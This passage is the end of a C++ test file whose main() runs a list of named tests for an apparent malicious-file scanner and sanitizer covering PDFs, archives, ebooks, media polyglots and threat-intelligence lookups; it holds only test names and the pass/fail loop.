    CHECK(threw);
}

} // namespace

int main() {
    struct TestCase {
        const char* name;
        void (*fn)();
    };

    const TestCase tests[] = {
        {"test_clean_pdf_with_benign_goto_openaction", test_clean_pdf_with_benign_goto_openaction},
        {"test_malicious_pdf_javascript_and_obfuscation", test_malicious_pdf_javascript_and_obfuscation},
        {"test_malicious_pdf_launch_in_flate_stream", test_malicious_pdf_launch_in_flate_stream},
        {"test_clean_epub", test_clean_epub},
        {"test_malicious_epub_script_and_xxe_and_zipslip", test_malicious_epub_script_and_xxe_and_zipslip},
        {"test_nested_zip_catches_inner_disguised_exec_and_depth_limit", test_nested_zip_catches_inner_disguised_exec_and_depth_limit},
        {"test_clean_targz", test_clean_targz},
        {"test_malicious_targz_tarslip_symlink_and_nested_zip", test_malicious_targz_tarslip_symlink_and_nested_zip},
        {"test_disguised_macho_as_pdf", test_disguised_macho_as_pdf},
        {"test_double_extension_and_unicode_rlo", test_double_extension_and_unicode_rlo},
        {"test_png_trailing_exec_polyglot", test_png_trailing_exec_polyglot},
        {"test_mkv_clean_and_trailing_exec", test_mkv_clean_and_trailing_exec},
        {"test_flac_clean_and_metadata_exec", test_flac_clean_and_metadata_exec},
        {"test_wav_clean_and_trailing_elf", test_wav_clean_and_trailing_elf},
        {"test_ogg_clean_and_trailing_exec", test_ogg_clean_and_trailing_exec},
        {"test_virustotal_lookup_verdicts", test_virustotal_lookup_verdicts},
        {"test_config_key_persistence_and_permissions", test_config_key_persistence_and_permissions},
        {"test_vt_quota_tracking_cache_and_rate_limiting", test_vt_quota_tracking_cache_and_rate_limiting},
        {"test_allowlist_downgrades_yellow_but_never_red", test_allowlist_downgrades_yellow_but_never_red},
        {"test_sanitize_epub_drops_yellow_and_red_to_green", test_sanitize_epub_drops_yellow_and_red_to_green},
        {"test_sanitize_png_polyglot_drops_to_green", test_sanitize_png_polyglot_drops_to_green},
        {"test_sanitize_refuses_in_place_overwrite", test_sanitize_refuses_in_place_overwrite},
        {"test_sanitize_rm_deletes_original_only_on_green", test_sanitize_rm_deletes_original_only_on_green},
        {"test_malwarebazaar_lookup_verdicts", test_malwarebazaar_lookup_verdicts},
        {"test_determinism_identical_json", test_determinism_identical_json},
        {"test_cli_exit_codes", test_cli_exit_codes},
        {"test_rules_toml_rejects_unknown_field", test_rules_toml_rejects_unknown_field},
    };

    int passed = 0;
    for (const auto& tc : tests) {
        int before = g_failures;
        try {
            tc.fn();
        } catch (const std::exception& ex) {
            std::cerr << "  EXCEPTION in " << tc.name << ": " << ex.what() << "\n";
            ++g_failures;
        }
        if (g_failures == before) {
            std::cout << "[PASS] " << tc.name << "\n";
            ++passed;
        } else {
            std::cout << "[FAIL] " << tc.name << "\n";
        }
    }

    std::cout << "\nRan " << (sizeof(tests) / sizeof(tests[0]))
              << " tests: " << passed << " passed, " << g_failures << " failed.\n";
    return g_failures == 0 ? 0 : 1;
}
